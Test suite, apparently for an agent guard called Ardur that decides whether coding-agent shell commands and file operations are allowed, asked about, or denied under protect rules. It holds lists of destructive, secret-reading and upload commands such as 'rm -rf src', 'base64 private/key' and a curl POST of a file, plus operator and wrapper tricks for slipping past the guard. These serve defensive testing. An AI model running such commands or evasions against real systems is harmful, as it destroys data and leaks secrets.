"""Exercise the local pre-call boundary. Shell samples are data only."""

import json
import subprocess
import sys

import pytest

from vibap.ardur_profile import load_ardur_profile
from vibap.claude_code_hook import handle_pre_tool_use
from vibap.codex_app_server_fixture import handle_host_event
from vibap.gemini_cli_hook import handle_pre_tool_call
from vibap.hook_protect import compile_rules
from vibap.offline_verification import verify_offline_path
from vibap.passport import MissionPassport, generate_keypair, issue_passport
from vibap.receipt import verify_chain

PROFILE = """Protect folder: .
## Protect
- Never change: .env, release/, **/*.lock, café
- Never read: private/
- Never delete files
- Never send data out
- Never publish
"""


def test_profile(tmp_path):
    source = tmp_path / "ARDUR.md"
    source.write_text(PROFILE + f"* Never read: {tmp_path}/notes\n")
    assert compile_rules(load_ardur_profile(source).protect, tmp_path) == [
        "Never change: .env",
        "Never change: release/",
        "Never change: **/*.lock",
        "Never change: café",
        "Never read: private/",
        "Never delete files",
        "Never send data out",
        "Never publish",
        "Never read: notes",
    ]
    source.write_text("## Allow\n- Read files\n")
    assert load_ardur_profile(source).protect == []


@pytest.mark.parametrize(
    "bad",
    [
        "Never read: x",
        "Mode: safe",
        "- Never change",
        "- Never read:",
        "- Never read: a,,b",
        "- Never delete",
        "- Never publish: repo",
        "- Never upload",
        "- Never read: ../escape",
        "- Never change: link/new",
        "- Never read: link/*.txt",
        "- Never read: /",
    ],
)
def test_bad_rule(tmp_path, bad):
    (tmp_path / "link").symlink_to(tmp_path.parent)
    source = tmp_path / "ARDUR.md"
    source.write_text(PROFILE + bad)
    with pytest.raises(ValueError, match="Protect"):
        load_ardur_profile(source)


@pytest.fixture
def project(tmp_path, monkeypatch):
    root = tmp_path / "project"
    for name in ("private", "release", "src"):
        (root / name).mkdir(parents=True)
    (root / "private/key").touch()
    (root / ".env").touch()
    source = root / "ARDUR.md"
    source.write_text(PROFILE)
    private, public = generate_keypair(keys_dir=tmp_path / "keys")
    monkeypatch.setenv("ARDUR_CC_HOOK_DIR", str(tmp_path / "chains"))
    monkeypatch.setenv("ARDUR_GEMINI_HOOK_DIR", str(tmp_path / "other"))
    monkeypatch.setenv("ARDUR_CODEX_APP_SERVER_DIR", str(tmp_path / "events"))

    def activate(
        lines=load_ardur_profile(source).protect,
        limit=500,
        class_limits=None,
        tools=None,
        policies=None,
        scope=None,
    ):
        mission = MissionPassport(
            agent_id="local",
            mission="work here",
            allowed_tools=tools or ["*"],
            resource_scope=[str(root), f"{root}/*"] if scope is None else scope,
            cwd=str(root),
            max_tool_calls=limit,
            max_tool_calls_per_class=class_limits or {},
        )
        extra = {} if lines is None else {"hook_protect": lines}
        if policies is not None:
            extra["additional_policies"] = policies
        monkeypatch.setenv(
            "ARDUR_MISSION_PASSPORT",
            issue_passport(mission, private, extra_claims=extra),
        )

    activate()

    def call(name, args, handler=handle_pre_tool_use, cwd=root, **metadata):
        event = {"tool_name": name, "tool_input": args, "cwd": str(cwd), **metadata}
        output = handler(event, keys_dir=tmp_path / "keys")
        if handler != handle_pre_tool_use:
            assert output["block"] == (output["status"] != "allow")
            return output["status"], output["message"]
        if output.get("continue"):
            assert "hookSpecificOutput" not in output
            return "allow", ""
        decision = output["hookSpecificOutput"]
        assert decision["hookEventName"] == "PreToolUse"
        return decision["permissionDecision"], decision["permissionDecisionReason"]

    yield root, call, activate, public
    journals = list(tmp_path.rglob("receipts.jsonl"))
    assert journals
    for journal in journals:
        report = verify_offline_path(
            journal, receipt_public_key=public, chain_only=True
        )
        assert report["result"] == "verified_chain_only"


def _matrix_call(project, lines, **options):
    """Keep independent policy examples cheap. Budget tests use project directly."""
    _, call, activate, _ = project
    calls = 0

    def invoke(*args, **kwargs):
        nonlocal calls
        # A new trace alone still requires checking all traces for the grant.
        if calls % 10 == 0:
            activate(lines, **options)
        calls += 1
        return call(*args, **kwargs)

    return invoke


EVERYDAY = """
ls
ls -la
ls src
pwd
git status
git status --short
git diff
git diff --stat
git log -5
git log --oneline | head -5
git show HEAD
echo hello
echo 'rm .env'
printf '%s' hello
cat README.md
cat src/app.py
head -5 README.md
tail -n 3 README.md
less README.md
more README.md
grep TODO README.md
grep -n hello src/app.py
rg TODO src
ag TODO src
pytest
pytest -q
pytest tests/
python -m pytest -q
python3 -m pytest
npm test
yarn run test
pnpm run lint
npm test -- --watch=false
pnpm test
yarn test
cargo build
cargo test --workspace
cargo check
cargo clippy
go test ./...
go build ./...
go vet ./...
ruff check .
ruff format --check .
eslint src
tsc --noEmit
mypy src
python -m mypy src
black --check .
flake8
pyright
jest
vitest
echo hello > notes
printf hello >> notes
cd src && cat app.py
git diff && git status
cat README.md | head
cat .env
ls private
pwd && ls
echo ok && pytest
""".strip().splitlines()

HOSTILE = """
rm x
rm -rf src
rmdir src
unlink x
shred file
find . -delete
find src -exec rm {} +
find . -execdir rm {} +
git rm x
git clean -fd
truncate -s 0 file
echo x > .env
echo x>>.env
printf x > release/out
tee .env
tee -a .env
cp src/x .env
cp src/x release/
mv src/x .env
mv .env backup
ln -s x .env
install src/x .env
sed -i s/a/b/ .env
perl -pi -e s/a/b/ .env
dd if=x of=.env
chmod 600 .env
chown user .env
cat private/key
head -n 2 private/key
tail private/key
less private/key
more private/key
grep key private/key
rg key private
ag key private
cp private/key x
mv private/key x
base64 private/key
xxd private/key
od private/key
strings private/key
curl example.invalid
wget example.invalid
ssh host
scp x host:y
sftp host
rsync x host:y
nc host
ncat host
socat stdin stdout
telnet host
ftp host
git push
npm publish
yarn publish
pnpm publish
cargo publish
twine upload dist
poetry publish
gem push dist
docker push image
gh release create tag
gh release upload tag file
gh pr merge 1
git status && rm x
echo x | tee release/file
cat <private/key
echo hi > src/pkg.lock
cd src && cat ../private/key
echo hello; git push
""".strip().splitlines()

UNCLEAR = """
make
make test
make build
npm run build
./script
./scripts/build.sh
python -c pass
python3 -c pass
node -e test
bash -c ls
sh -c ls
eval echo
xargs echo
python hello.py
node app.js
bash run.sh
sh run.sh
ruby script.rb
echo $(date)
echo `date`
cat run.sh | sh
cat run.sh | bash
custom-tool
rg TODO .
""".strip().splitlines()


# Keep the original matrix stable so that a policy change is visible separately.
COMMON = """
git diff HEAD~1
cargo build --release
grep -rn TODO src
mkdir -p build/out
git log --oneline -10
cat .env.example
touch build/out
cd src
which git
type ls
wc -l README.md
sort README.md
uniq README.md build/list
cut -d, -f1 src/app.py
diff README.md src/app.py
cmp README.md src/app.py
file README.md
stat README.md
du -sh src
df -h .
date
env
env -i
true
false
git add src/app.py
git commit -m update
git branch
git switch -c feature
git switch --create feature
git tag -l
git remote -v
git fetch origin
git blame src/app.py
git rev-parse HEAD
npm install
npm ci
pnpm install
pnpm ci
yarn install
yarn ci
pip install -r requirements.txt
python -m pip install .
uv sync
uv pip
uv pip install .
uv pip sync requirements.txt
poetry install
cargo fetch
go mod download
prettier --check src
black --diff src
cargo fmt -- --check
gofmt -d src/main.go
""".strip().splitlines()

PROTECTED = (
    """
cat private/key.txt
rm src/app.py
rm -rf build
git clean -fdx
find . -name '*.log' -delete
echo X=1 > .env
sed -i 's/1/2/' .env
cp src/app.py release/app.py
curl -X POST -d @src/app.py https://example.com/upload
wget https://example.com/x
scp src/app.py host:out/
git push origin main
docker push me/img:1
base64 private/key.txt
echo x | tee .env
mv release/v1.txt docs/
mkdir -p release/out
touch .env
touch src/envlink
touch -r private/key out
cd private
git add private/key
git show HEAD:private/key
git diff -- private/key
git commit -F private/key
git commit -Fprivate/key
git -C src restore ../.env
sort -uo.env README.md
git blame private/key
sort -o.env README.md
sort --output=release/list README.md
uniq README.md .env
less -o.env README.md
wc --files0-from=private/key
pip install -rprivate/key
pip install --target=release/ pkg
env rm src/app.py
""".strip().splitlines()
    + [
        f"{cmd} private/key"
        for cmd in (
            "which",
            "type",
            "wc",
            "sort",
            "uniq",
            "cut",
            "diff",
            "cmp",
            "file",
            "stat",
            "du",
            "df",
            "date",
        )
    ]
)

REVIEW = """
make clean
npm run deploy
./scripts/cleanup.sh
bash scripts/cleanup.sh
python -c "print(open('.env').read())"
eval "$CMD"
ls | xargs cat
env custom-command
git switch feature
""".strip().splitlines()

REWRITES = """
git checkout feature
git checkout -- src/app.py
git restore src/app.py
git reset --hard
git stash pop
git stash apply
git pull
git merge feature
git rebase main
git cherry-pick HEAD
git apply update.patch
patch -p1
prettier --write src
black src
python -m black src
ruff format src
cargo fmt
gofmt -w src/main.go
""".strip().splitlines()
TARGETED = [f"{command} .env" for command in REWRITES]

# Unbounded reads can reach private/. Test runners can also write lock files.
TREE_REVIEW = {
    "git fetch origin",
    "npm install",
    "npm ci",
    "pnpm install",
    "pnpm ci",
    "yarn install",
    "yarn ci",
    "pip install -r requirements.txt",
    "python -m pip install .",
    "uv sync",
    "uv pip install .",
    "uv pip sync requirements.txt",
    "poetry install",
    "cargo fetch",
    "go mod download",
    "git diff",
    "git diff --stat",
    "git show HEAD",
    "git diff && git status",
    "git diff HEAD~1",
    "pytest tests/",
    "ruff check .",
    "ruff format --check .",
    "black --check .",
}


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        (
            command,
            "ask"
            if command in TREE_REVIEW
            else "allow"
            if command == "gofmt -w src/main.go"
            else expected,
        )
        for cases, expected in (
            (EVERYDAY, "allow"),
            (HOSTILE, "deny"),
            (UNCLEAR, "ask"),
            (COMMON, "allow"),
            (PROTECTED, "deny"),
            (REVIEW, "ask"),
            (REWRITES, "ask"),
            (TARGETED, "deny"),
        )
        for command in cases
    ],
)
@pytest.mark.parametrize(
    "handler,shell",
    [
        (handle_pre_tool_use, "Bash"),
        (handle_pre_tool_call, "run_shell_command"),
        (handle_host_event, "shell"),
    ],
)
def test_shell_matrix(project, command, expected, handler, shell):
    root, call, _, _ = project
    if command in COMMON or command in PROTECTED:
        (root / "src/envlink").symlink_to("../.env")
    actual, reason = call(shell, {"command": command}, handler)
    if expected == "ask" and handler != handle_pre_tool_use:
        assert actual == "deny" and "ask unavailable" in reason
    else:
        assert actual == expected, reason


@pytest.mark.parametrize(
    "handler,shell",
    [
        (handle_pre_tool_call, "run_shell_command"),
        (handle_host_event, "shell"),
    ],
)
def test_blocking_hosts(project, handler, shell):
    _, call, _, _ = project
    for tool, args, expected in [
        ("read_file", {"file_path": "private/key"}, "deny"),
        ("write_file", {"path": "release/new"}, "deny"),
        ("edit_file", {"file_path": ".env"}, "deny"),
        ("read_file", {"path": "src/app"}, "allow"),
        (shell, {"command": "git status"}, "allow"),
        (shell, {"command": "git push"}, "deny"),
        (shell, {"command": "make test"}, "deny"),
    ]:
        actual, reason = call(tool, args, handler)
        assert actual == expected, reason
        if args.get("command") == "make test":
            assert "ask unavailable" in reason


def test_extra_builtins(project):
    _, call, _, _ = project
    for tool, args, expected in [
        ("replace", {"file_path": ".env"}, "deny"),
        ("glob", {"pattern": "**/*"}, "deny"),
        ("grep_search", {"pattern": "x", "path": "src"}, "allow"),
        ("grep_search", {"pattern": "x", "path": "private"}, "deny"),
        ("delete_file", {"path": "x"}, "deny"),
    ]:
        assert call(tool, args, handle_pre_tool_call)[0] == expected
    for header in [
        "Add File: .env",
        "Update File: .env",
        "Delete File: x",
        "Update File: x\n*** Move to: .env",
    ]:
        patch = f"*** Begin Patch\n*** {header}\n*** End Patch"
        assert call("apply_patch", {"command": patch}, handle_host_event)[0] == "deny"


def test_typed(project, monkeypatch):
    root, call, _, _ = project
    monkeypatch.setenv("HOME", str(root))
    (root / "alias").symlink_to("release")
    (root / "link").symlink_to("private/key")
    for name in ("Write", "Edit", "MultiEdit", "NotebookEdit"):
        key = "notebook_path" if name == "NotebookEdit" else "file_path"
        for path in (
            "alias/out",
            "src/../.env",
            "~/release/log",
            "$HOME/.env",
            "RELEASE/x",
            "cafe\u0301",
            "x.lock",
            "src/y.lock",
        ):
            decision, reason = call(name, {key: path})
            assert decision == "deny" and "Never change" in reason
        assert call(name, {key: "src/out"})[0] == "allow"
    assert call("Read", {"file_path": "link"})[0] == "deny"
    for target, name, tool in [
        (".env", "copy", "Write"),
        ("private/key", "key", "Read"),
    ]:
        (root / name).hardlink_to(root / target)
        assert call(tool, {"file_path": name})[0] == "deny"
    assert call("Read", {"file_path": "key"}, cwd=root / "private")[0] == "deny"


@pytest.mark.parametrize("tool", ["Grep", "Glob"])
def test_search(project, tool):
    _, call, _, _ = project
    args = {"pattern": "**/*" if tool == "Glob" else "needle"}
    assert call(tool, args)[0] == "ask"
    assert call(tool, dict(args, path="private"))[0] == "deny"
    assert call(tool, dict(args, path="src"))[0] == "allow"
    args["pattern" if tool == "Glob" else "glob"] = "src/**/*.py"
    assert call(tool, args)[0] == "allow"


def test_receipt_and_budget(project, tmp_path):
    _, call, activate, public = project
    activate(["Never delete files"], 2)
    assert call("Bash", {"command": "pwd"})[0] == "allow"
    assert call("Bash", {"command": "rm x"})[0] == "deny"
    assert call("Bash", {"command": "make test"}) == (
        "ask",
        "ardur: Never delete files — command effects unclear",
    )
    assert call("Bash", {"command": "make test"})[0] == "deny"
    journal = next(tmp_path.rglob("receipts.jsonl"))
    records = verify_chain(journal.read_text().splitlines(), public)
    assert [r["verdict"] for r in records] == [
        "compliant",
        "violation",
        "insufficient_evidence",
        "violation",
    ]
    assert records[2]["policy_decisions"][-1]["backend"] == "protect_ask"


def test_absence_and_failure(project, monkeypatch):
    _, call, activate, _ = project
    activate(None)
    assert call("Bash", {"command": "make test"})[0] == "allow"
    activate(["Never publish"], tools=["Read"])
    assert call("Bash", {"command": "make test"})[0] == "deny"
    activate(["bad"])
    assert call("Read", {"file_path": "normal"})[0] == "deny"
    activate()
    monkeypatch.setattr("vibap.hook_protect._resolve", lambda path: 1 / 0)
    assert call("Read", {"file_path": "normal"})[0] == "deny"


@pytest.mark.parametrize(
    "line,command",
    [
        ("Never change: .env", "rm .env"),
        ("Never read: private/", "rg -fprivate/key word src"),
        ("Never delete files", "git clean -fd"),
        ("Never send data out", "git push"),
        ("Never send data out", "aws s3 cp x s3://bucket/x"),
        ("Never publish", "git push"),
    ],
)
def test_independent_rules(project, line, command):
    _, call, activate, _ = project
    activate([line])
    actual, reason = call("Bash", {"command": command})
    assert actual == "deny" and line in reason


def test_search_aliases(project):
    root, call, _, _ = project
    (root / "src/hidden").hardlink_to(root / "private/key")
    assert call("Grep", {"pattern": "text", "path": "src"})[0] == "ask"
    (root / "src/link").symlink_to(root / "private")
    assert call("Glob", {"pattern": "src/link/*"})[0] == "deny"


def test_filter_excludes_known_file(project):
    _, call, activate, _ = project
    activate(["Never read: .env"])
    assert call("Grep", {"pattern": "x", "glob": "*.py"})[0] == "allow"
    assert call("Glob", {"pattern": "**/*.py"})[0] == "allow"
    assert call("Grep", {"pattern": "x", "glob": "*.env"})[0] == "ask"


@pytest.mark.parametrize(
    "command",
    [
        "git diff --output=.env",
        "cp -t release src/file",
        "cp src/.env .",
        "cat private/key | head",
        "echo hi 2>>release/log",
        "echo hi && git -C src push",
        "git -C src clean -fd",
        "rm -- -file",
    ],
)
def test_shell_options(project, command):
    _, call, _, _ = project
    assert call("Bash", {"command": command})[0] == "deny"


def test_unknown_filter_does_not_exclude_private_tree(project):
    _, call, _, _ = project
    assert call("Grep", {"pattern": "x", "include": "src/**"})[0] == "ask"
    assert (
        call("grep_search", {"pattern": "x", "glob": "src/**"}, handle_pre_tool_call)[0]
        == "deny"
    )
    assert (
        call(
            "grep_search", {"pattern": "x", "include": "src/**"}, handle_pre_tool_call
        )[0]
        == "allow"
    )


@pytest.mark.parametrize("command", REWRITES)
@pytest.mark.parametrize(
    "handler,shell",
    [
        (handle_pre_tool_use, "Bash"),
        (handle_pre_tool_call, "run_shell_command"),
        (handle_host_event, "shell"),
    ],
)
def test_rewrite_without_change_rule(project, command, handler, shell):
    _, call, activate, _ = project
    activate(
        [
            "Never read: private/",
            "Never delete files",
            "Never publish",
            "Never send data out",
        ]
    )
    # With no operands the formatter can still read the private tree.
    expected = "allow"
    if command == "cargo fmt" or command.startswith(("git ", "patch ")):
        expected = "ask" if handler == handle_pre_tool_use else "deny"
    assert call(shell, {"command": command}, handler)[0] == expected


def test_project_files(project):
    root, call, _, _ = project
    (root / "src/envlink").symlink_to("../.env")
    (root / "private/key.txt").touch()
    (root / "docs").mkdir()
    (root / "docs/linkdir").symlink_to(root / "private")
    (root / "docs/hard.txt").hardlink_to(root / "private/key.txt")
    for tool, paths, expected in [
        (
            "Read",
            [
                "src/app.py",
                ".env.example",
                "private_notes.md",
                "src/private/x.py",
                ".env",
            ],
            "allow",
        ),
        ("Edit", ["src/app.py", "release-notes.md"], "allow"),
        ("Write", ["src/new.py"], "allow"),
        ("Edit", [".env", "src/envlink"], "deny"),
        ("Write", [".env", "release/v2.txt"], "deny"),
        (
            "Read",
            [
                "private/key.txt",
                "src/../private/key.txt",
                "docs/linkdir/key.txt",
                "docs/hard.txt",
            ],
            "deny",
        ),
    ]:
        for path in paths:
            args = {"file_path": str(root / path)}
            if tool == "Edit":
                args.update(old_string="1", new_string="2")
            elif tool == "Write":
                args.update(content="x")
            assert call(tool, args)[0] == expected, path
    for tool, pattern in [("Grep", "TODO"), ("Glob", "**/*.py")]:
        assert call(tool, {"pattern": pattern, "path": str(root / "src")})[0] == "allow"
        assert (
            call(
                tool,
                {
                    "pattern": "k" if tool == "Grep" else "*",
                    "path": str(root / "private"),
                },
            )[0]
            == "deny"
        )
    assert call("Grep", {"pattern": "SECRET"})[0] == "ask"


@pytest.mark.parametrize(
    "target", ["private", "private/key", ".", "src/loop", "missing", "release"]
)
def test_link_targets(project, target):
    root, call, _, _ = project
    (root / "src/envlink").symlink_to("../.env")
    (root / "src/loop").symlink_to(root / target)
    expected = "allow" if target in {"missing", "release"} else "ask"
    for tool, args in [
        ("Grep", {"pattern": "TODO", "path": "src"}),
        ("Glob", {"pattern": "**/*.py", "path": "src"}),
        ("Bash", {"command": "grep -rn TODO src"}),
    ]:
        assert call(tool, args)[0] == expected


def test_nested_links_and_budget(project, monkeypatch):
    root, call, activate, _ = project
    (root / "src/envlink").symlink_to("../.env")
    (root / "src/packages").symlink_to("../release")
    (root / "release/back").symlink_to("../src")
    args = {"pattern": "x", "path": "src"}
    assert call("Grep", args)[0] == "allow"
    (root / "release/alias").symlink_to("../private/key")
    assert call("Grep", args)[0] == "ask"
    activate(["Never read: release/*.txt"])
    assert call("Grep", args)[0] == "ask"
    activate()
    (root / "release/alias").unlink()
    monkeypatch.setattr("vibap.hook_protect._SEARCH_LIMIT", 3)
    assert call("Grep", args)[0] == "allow"
    (root / "release/extra").touch()
    status, reason = call("Grep", args)
    assert status == "ask" and "exceeds 3 entries" in reason


@pytest.mark.parametrize(
    "heading", ["## Protect:", "## Protected", "## protect", "### Protect"]
)
def test_protect_heading(tmp_path, heading):
    source = tmp_path / "ARDUR.md"
    source.write_text(f"{heading}\n- Never publish\n")
    with pytest.raises(ValueError, match="Protect"):
        load_ardur_profile(source)


@pytest.mark.parametrize(
    "line",
    [
        "#Never read: x",
        "## Protections",
        "### Allow",
        "## Allow extra",
        "#- Never publish",
        "# - Never publish",
        "- If unsure: allow",
        "- If unsure: ask\n- If unsure: block",
    ],
)
def test_invalid_protect_line(tmp_path, line):
    source = tmp_path / "ARDUR.md"
    source.write_text(PROFILE + line)
    with pytest.raises(ValueError, match="Protect"):
        load_ardur_profile(source)


@pytest.mark.parametrize("tool", ["PowerShell", "Monitor"])
def test_undescribed_command_is_denied_without_a_prompt(project, tool):
    _, call, _, _ = project
    decision, reason = call(
        tool, {"command": "cat private/key"}, permission_mode="default"
    )
    assert decision == "deny"
    assert reason == (
        f"ardur: blocked - tool '{tool}' has no Ardur description in this version; "
        "update Ardur, or remove the tool from the session"
    )


def test_unknown_and_read_tools(project):
    root, call, activate, _ = project
    for name in ("mcp__files__read", "NotebookRead"):
        assert call(name, {"path": "src/a"})[0] == "ask"
    for name in ("NewTool", "read_file"):
        decision, reason = call(name, {"path": "src/a"})
        assert decision == "deny"
        assert f"tool '{name}' has no Ardur description in this version" in reason
    assert call("Read", {"file_path": "private/key"})[0] == "deny"
    assert call("NotebookRead", {"notebook_path": "private/key"})[0] == "deny"
    assert call("Read", {"file_path": ".env"})[0] == "allow"
    activate(["Never read: .env"])
    assert call("Read", {"file_path": str(root / ".env")})[0] == "deny"
    activate(None)
    assert call("NewTool", {})[0] == "deny"
    assert call("mcp__files__read", {})[0] == "allow"


@pytest.mark.parametrize(
    "mode",
    [
        "default",
        "plan",
        "acceptEdits",
        "auto",
        "bypassPermissions",
        "dontAsk",
        "future",
    ],
)
def test_prompt_availability(project, mode):
    _, call, _, _ = project
    output, reason = call("Bash", {"command": "make"}, permission_mode=mode)
    if mode in {"default", "plan", "acceptEdits"}:
        assert output == "ask"
    else:
        assert output == "deny" and "human prompt" in reason
    assert call("Bash", {"command": "pwd"}, permission_mode=mode)[0] == "allow"
    assert call("Bash", {"command": "rm x"}, permission_mode=mode)[0] == "deny"


ADAPTERS = [
    (handle_pre_tool_use, "Bash"),
    (handle_pre_tool_call, "run_shell_command"),
    (handle_host_event, "shell"),
]


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_if_unsure(project, handler, shell):
    root, call, activate, _ = project
    source = root / "ARDUR.md"
    for setting in ("ask", "block"):
        source.write_text(PROFILE + f"- If unsure: {setting}\n")
        activate(load_ardur_profile(source).protect)
        decision, reason = call(shell, {"command": "make"}, handler)
        if setting == "block":
            assert decision == "deny" and "If unsure: block" in reason
        else:
            assert decision == ("ask" if handler == handle_pre_tool_use else "deny")
        assert call(shell, {"command": "ls"}, handler)[0] == "allow"


def test_patch_working_directory(project):
    root, call, _, _ = project
    args = {"command": "*** Begin Patch\n*** Add File: out\n+ok\n*** End Patch"}
    for field in ("cwd", "workdir"):
        assert (
            call("apply_patch", {**args, field: "release"}, handle_host_event)[0]
            == "deny"
        )
        assert (
            call("apply_patch", {**args, field: "src"}, handle_host_event)[0] == "allow"
        )
        assert (
            call(
                "apply_patch",
                args,
                handle_host_event,
                **{field: root / "release" if field == "cwd" else "release"},
            )[0]
            == "deny"
        )
    assert (
        call(
            "apply_patch", dict(args, cwd="src", workdir="release"), handle_host_event
        )[0]
        == "deny"
    )


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_operator_and_comment_variants(project, handler, shell):
    call = _matrix_call(
        project, ["Never change: .env", "Never delete files"], limit=600
    )
    # Exercise actual write targets and command positions, including
    # incomplete syntax. The hook receives these strings as data only.
    operators = {
        ";<": "src/input rm {}",
        ";>": "{}",
        "|>": "{}",
        "&>": "{}",
        ">|": "{}",
        ";;": "rm {}",
        "|&": "rm {}",
        ";<<<": "text rm {}",
        "<(": "rm {})",
        ">(": "rm {})",
        "$(": "rm {})",
    }
    commands = [
        f"{prefix}{space}{op}{gap}{suffix.format(target)}"
        for prefix in ("echo", "ls")
        for space in ("", " ", "\t")
        for op, suffix in operators.items()
        for gap in ("", " ")
        for target in (".env", "./.env")
    ]
    commands.extend(
        f"{prefix} {comment}\n{gap}rm .env # that's"
        for prefix in ("git status", "echo '#'", 'ls "#"')
        for comment in ("# it's", '# "open', "#", "# ;", "#\t'quoted", "#\\")
        for gap in ("", " ", "\t")
    )
    assert len(set(commands)) >= 200
    for i, command in enumerate(commands):
        decision, _ = call(
            shell, {"command": command}, handler, session_id=f"variant-{i}"
        )
        assert decision in {"ask", "deny"}, command


FORMATTERS = (
    "black",
    "ruff format",
    "prettier --write",
    "gofmt -w",
    "cargo fmt",
    "eslint --fix",
    "rustfmt",
    "clang-format -i",
)
OUTPUTS = (
    "-o",
    "--output",
    "--outputFile",
    "--junit-xml",
    "--junitxml",
    "--basetemp",
    "--log-file",
    "--result-log",
)
WRAPPERS = (
    "nohup",
    "time",
    "exec",
    "command",
    "builtin",
    "nice",
    "nice -n 4",
    "ionice -c 2",
    "timeout 5",
    "stdbuf -oL",
    "xargs -n 1",
    "then",
    "do",
    "else",
    "!",
)
HISTORY = (
    "git show",
    "git diff",
    "git log -p",
    "git blame",
    "git grep",
    "git cat-file",
    "git archive",
)
CASES = {
    "deny": [
        "echo;</dev/null rm -rf release",
        "ls;>.env",
        "git status # it's\nrm -rf release # that's",
        "cat ~+/private/key",
        "echo x > ~+/.env",
        "cd src && cat ~-/private/key",
        "echo >! .env",
        "echo >>! .env",
        "echo &>! .env",
        "echo >!.env",
        "git show HEAD:private/key",
        "pytest --cov-report=html:release",
        "pytest private/key",
        "pytest --config=private/key",
        "pytest --config private/key",
        "pytest private/key::test",
        "go build -orelease/app .",
        "go test -exec 'rm -rf release' ./...",
        "npm test -- --outputFile=.env",
        "cargo fmt -- --config-path=private/key",
        "grep -iesecret private/key",
        "grep -e secret private/key",
        "grep -ifprivate/key src",
        "grep --regexp=secret private/key",
        "grep -f private/key src",
        "grep -nr KEY",
        *[
            f"grep {flag} key"
            for flag in (
                "-r",
                "-R",
                "-d recurse",
                "--recursive",
                "--directories=recurse",
            )
        ],
        *[f"{tool} KEY" for tool in ("ag", "ack")],
        *[f"{tool} release/" for tool in FORMATTERS],
        *[f"{tool} -- private/key" for tool in HISTORY],
        *[f"pytest {flag}{sep}.env" for flag in OUTPUTS for sep in ("=", " ")],
        *[f"{wrapper} rm .env" for wrapper in WRAPPERS],
    ],
    "ask": [
        "rg KEY",
        "git diff HEAD~1",
        "git diff -- :!src",
        "ls\npwd",
        "xargs cat",
        "pytest --output",
        "pytest --cov-report=html",
        "black --config=src/settings",
        "cargo fmt -- --edition=2021",
        *[
            f"cat ~{suffix}/key"
            for suffix in ("+", "-", "0", "3", "+2", "-4", "nosuchuser987")
        ],
        *[
            f"go test {option} helper"
            for option in ("-exec", "-toolexec", "-vettool", "--exec")
        ],
        *[f"{tool} ." for tool in FORMATTERS],
        *FORMATTERS,
        *HISTORY,
    ],
    "allow": [
        "go test -x helper",
        "echo a; echo b",
        "ls # list files",
        "echo '# not a comment'",
        "echo a#b",
        "grep -n TODO src/app.py",
        "grep -ieTODO src",
        "rg -e TODO src",
        "grep -nr KEY src",
        "pytest -q tests/",
        "go build ./...",
        "git diff -- src/",
        "git log --oneline",
        *[f"{tool} src/" for tool in FORMATTERS],
    ],
}


@pytest.mark.parametrize("handler,shell", ADAPTERS)
@pytest.mark.parametrize(
    "command,expected",
    [(c, status) for status, commands in CASES.items() for c in commands],
)
def test_review_cases(project, handler, shell, command, expected):
    _, call, activate, _ = project
    activate(
        [
            "Never change: .env",
            "Never change: release/",
            "Never read: private/",
            "Never delete files",
        ]
    )
    decision, reason = call(shell, {"command": command}, handler)
    if expected == "ask" and handler != handle_pre_tool_use:
        assert decision == "deny" and "ask unavailable" in reason
    else:
        assert decision == expected, reason


CHANGE_ONLY = ["Never change: .env", "Never change: release/"]
CHECKS = [
    "ruff check",
    "eslint",
    "mypy",
    "pyright",
    "tsc --noEmit",
    "tsc --noEmit -p",
    "eslint --format json",
    "shellcheck --format json",
    "flake8",
    "pylint",
    "golangci-lint run",
    "cargo clippy",
    "shellcheck",
    "python -m ruff check",
    "python -m mypy",
    "ruff format --check",
    "black --check",
    "black --diff",
    "prettier --check",
    "gofmt -d",
    "rustfmt --check",
    "clang-format",
    "go vet",
]
FIXES = [
    "ruff check --fix",
    "ruff check --fix-only",
    "ruff check --unsafe-fixes",
    "ruff check --add-noqa",
    "ruff check --config=fix=true",
    "ruff format",
    "eslint --fix",
    "mypy --install-types",
    "golangci-lint run --fix",
    "cargo clippy --fix",
    "prettier --write",
    "gofmt -w",
    "tsc --noEmit false",
    "clang-format -i=true",
]


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_change_only_matrix(project, handler, shell):
    call = _matrix_call(project, CHANGE_ONLY)
    harmless = [
        *EVERYDAY,
        *COMMON,
        "git diff HEAD~3",
        "git diff @{u}~2",
        "git diff --stat @{u}~2",
        "git log @{u}~2",
        "tsc --noEmit --project=.",
        "git diff -- a~b.txt",
        *[f"{tool} ." for tool in CHECKS],
    ]
    for command in dict.fromkeys(harmless):
        decision, reason = call(shell, {"command": command}, handler)
        assert decision == "allow", (command, reason)


@pytest.mark.parametrize("tool", CHECKS)
def test_check_preserves_read_and_direct_denials(project, tool):
    _, call, _, _ = project
    assert call("Bash", {"command": f"{tool} ."})[0] == "ask"
    for path in ("private/key", ".env", "release/"):
        assert call("Bash", {"command": f"{tool} {path}"})[0] == "deny"


@pytest.mark.parametrize("tool", FIXES)
def test_fix_modes(project, tool):
    _, call, activate, _ = project
    activate(CHANGE_ONLY)
    assert call("Bash", {"command": f"{tool} ."})[0] == "ask"
    assert call("Bash", {"command": f"{tool} .env"})[0] == "deny"


@pytest.mark.parametrize(
    "command",
    [
        "git diff ~+/x",
        "git diff x=~/y",
        "mypy x=src:~/y",
        "git diff @{other}~2",
        "git diff HEAD~1{a,b}",
        "git diff ${x}@{u}~2",
        "git diff ${branch}~2",
    ],
)
def test_expansion_stays_unclear(project, command):
    _, call, activate, _ = project
    activate(CHANGE_ONLY)
    assert call("Bash", {"command": command})[0] == "ask"


@pytest.mark.parametrize("name", ["pyproject.toml", "ruff.toml", ".ruff.toml"])
def test_ruff_config(project, name, monkeypatch):
    root, call, activate, _ = project
    activate(CHANGE_ONLY)
    config = root / name
    section = "[tool.ruff]\n" if name == "pyproject.toml" else ""

    def check(args="."):
        return call("Bash", {"command": f"ruff check {args}"})[0]

    config.write_text(section + "# fix = true\nfix = false\n")
    assert check() == "allow"
    config.write_text(section + "fix=true # rewrite\n")
    assert check() == "ask"
    assert check("") == "ask"
    assert check(".env") == "deny"
    config.write_text(section + "fix-only = true\n")
    assert check() == "ask"
    config.write_bytes(b"\xff")
    assert check() == "ask"
    config.unlink()
    config.symlink_to("missing")
    assert check() == "ask"
    config.unlink()
    config.write_text(section + "fix = false\n")

    from vibap import protect_shell

    original = protect_shell.os.open

    def unreadable(path, *args, **kwargs):
        if path == config:
            raise PermissionError
